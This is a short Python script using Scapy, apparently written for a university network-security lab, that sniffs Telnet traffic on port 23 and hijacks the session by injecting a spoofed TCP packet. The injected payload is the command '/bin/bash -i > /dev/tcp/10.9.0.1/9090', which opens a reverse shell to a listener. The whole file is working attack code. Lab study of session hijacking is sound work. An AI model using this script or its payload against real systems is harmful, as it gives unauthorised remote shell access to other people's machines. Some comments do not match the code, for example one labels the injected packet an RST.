  GNU nano 4.8                                                             auto_reverse_shell.py                                                                        
# Automatic Reverse Shell from TCP SESSION HIJACK
# Jettapol Tuetrakul
# jt5326@nyu.edu
from scapy.all import *

def hijack_packet(pkt):
        sniffed_ip = pkt[IP]                                                                               #Get Sniffed IP
        sniffed_tcp = pkt[TCP]                                                                             #Get Sniffed TCP
        # print packet details
        print(f"src ip: {sniffed_ip.src}")
        print(f"src dst: {sniffed_ip.dst}")
        print(f"src port: {sniffed_tcp.sport}")
        print(f"dest port: {sniffed_tcp.dport}")
        print(f"seq: {sniffed_tcp.seq}")
        print(f"ack: {sniffed_tcp.ack}")
        print(f"flags: {sniffed_tcp.flags}")
        print(f"payload: {sniffed_tcp.payload}")

        # Looking for the last TCP packet
        if sniffed_tcp.dport == 23 and sniffed_tcp.flags == "A":                                            #Found a Telnet Connection
                print("==>hijacking session")
                #construct a packet and launch TCP session Hijack
                ip = IP(src=sniffed_ip.src, dst=sniffed_ip.dst)                                             #Constructing IP
                new_seq = sniffed_tcp.seq + len(sniffed_tcp.payload)                                        #Calculate new SEQ number
                tcp = TCP(sport=sniffed_tcp.sport, dport=23, flags="A", seq=new_seq, ack=sniffed_tcp.ack)   #Constructing TCP
                data = "\n /bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1\n"                               #Command to execute Reverse Bash Shell
                new_pkt = ip/tcp/data                                                                       #Constructing a packet
                send(new_pkt, verbose=0)                                                                    #Send RST packet
                print("==>session hijack!!: add txt file on target machine")
                exit(0)

        print("========================================")

f = "tcp port 23"                                                                                       #FILTER TCP 23 packet
sniff(iface="br-3cc6746ed899", filter=f, prn=hijack_packet)  